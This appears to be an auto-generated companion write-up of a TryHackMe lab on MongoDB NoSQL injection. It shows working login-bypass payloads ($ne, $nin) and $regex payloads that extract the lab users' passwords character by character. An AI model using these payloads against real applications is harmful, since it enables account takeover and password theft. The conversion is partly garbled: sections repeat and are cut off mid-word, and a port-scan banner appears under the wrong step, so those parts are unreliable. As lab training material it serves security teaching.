# NoSQL injection Basics

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B407CC6815732FA0`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: NoSQL injection Basics.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/NoSQL%20injection%20Basics.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Before we can learn about NoSQL injection, let's first take a look at what MongoDB is and how it works. MongoDB Much like MySQL, MariaDB, or PostgresSQL, MongoDB is another database where you can store data in an ordered way. MongoDB allows you to retrieve subsets of data in a quick and structured form. If you are familiar with relational databases, you can assume MongoDB works similarly to any other database. The major exception is that the information isn't stored on tables but rather in documents. You can think of these documents as a simple dictionary structure where key-value pairs are stored. In a way, they are very similar to what you would call a record on a traditional relational da

## Concept

Before we can learn about NoSQL injection, let's first take a look at what MongoDB is and how it works. MongoDB Much like MySQL, MariaDB, or PostgresSQL, MongoDB is another database where you can store data in an ordered way. MongoDB allows you to retrieve subsets of data in a quick and structured form. If you are familiar with relational databases, you can assume MongoDB works similarly to any other database. The major exception is that the information isn't stored on tables but rather in documents. You can think of these documents as a simple dictionary structure where key-value pairs are stored. In a way, they are very similar to what you would call a record on a traditional relational da

## Objective

Reproduce the documented solution for NoSQL injection Basics and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bypassing the Login Screen
- Logging in as Other Users
- Extracting Users' Passwords

## Tools

nmap, burpsuite, file, john

## Phases

### exploitation: Bypassing the Login Screen

Bypassing the login screen First of all, let's open the website on http://MACHINE_IP/ and send an incorrect user/pass to capture the request on Burp: The original captured login request looks like this: We now proceed to intercept another login request and modify the user and pass variables to send the desired arrays: This forces the database to return all user documents and as a result we are finally logged into the application: Answer the questions below When bypassing the login screen using t

**Expected:** ┌──(kali㉿kali)-[~]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn

.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Nmap? More like slowmap.🐢

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:80
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times may be slower.
[~] Starting Nma

### analysis: Logging in as Other Users

Logging in as other users We have managed to bypass the application's login screen, but with the former technique, we can only login as the first user returned by the database. By making use of the $nin operator, we are going to modify our payload so that we can control which user we want to obtain. First, the $nin operator allows us to create a filter by specifying criteria where the desired documents have some field, not in a list of values. So if we would want to log in as any user except for

Documented artifact:
user[$nin][]=admin&pass[$ne]=witty1&remember=on

do intercept

User:	pedro
Password:	<REDACTED_SECRET>
Full Name:	
email:	pcollins@nosql.int

user[$nin][]=admin&user[$nin][]=pedro&pass[$ne]=witty1&remember=on

do intercept

User:	john
Password:	<REDACTED_SECRET>
Full Name:	
email:	jsmith@nosql.int

user[$nin][]=admin&user[$nin][]=pedro&user[$nin][]=john&pass[$ne]=witty1&remember=on

do intercept

error cz only there are 3 users

**Expected:** returned by the database.

### exfiltration: Extracting Users' Passwords

Extracting users' passwords At this point, we have access to all of the accounts in the application. However, it is important to try to extract the actual passwords in use as they might be reused in other services. To accomplish this, we will be abusing the $regex operator to ask a series of questions to the server that allow us to recover the passwords via a process that resembles playing the game hangman. First, let's take one of the users discovered before and try to guess the length of his p

**Expected:** send to repeater 

getting pass admin

user=admin&pass[$regex]=^.{8}$&remember=on

Location: /sekr3tPl4ce.php

8 character

user=admin&pass[$regex]=^a.......$&remember=on

starts with a

user=admin&pass[$regex]=^ad......$&remember=on

ad

user=admin&pass[$regex]=^admin123$&remember=on

Location: /sekr3tPl4ce.php

so admin:admin123

User:	admin
Password:	<REDACTED_SECRET>
Full Name:	
email:	admin@nosql.int

yep 

now for pedro then john :)

user=pedro&pass[$regex]=^.{11}$&remember=on

Location: /sekr3tPl4ce.php

11 characters

user=pedro&pass[$regex]=^c..........$&remember=on

starts with c

user=pedro&pass[$regex]=^coolpass123$&remember=on

Location: /sekr3tPl4ce.php

so pedro:coolpass123

let's see

User:	pedro
Password:	<REDACTED_SECRET>
Full Name:	
email:	pcollins@nosql.int

yep :)

now john

user=john&pass[$regex]=^.{8}$&remember=on

8 characters

user=john&pass[$regex]=^10......$&remember=on

Location: /sekr3tPl4ce.php

starts with 1

user=john&pass[$regex]=^10584312$&remember=on

Location:

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `NoSQL injection Basics.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/NoSQL%20injection%20Basics.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
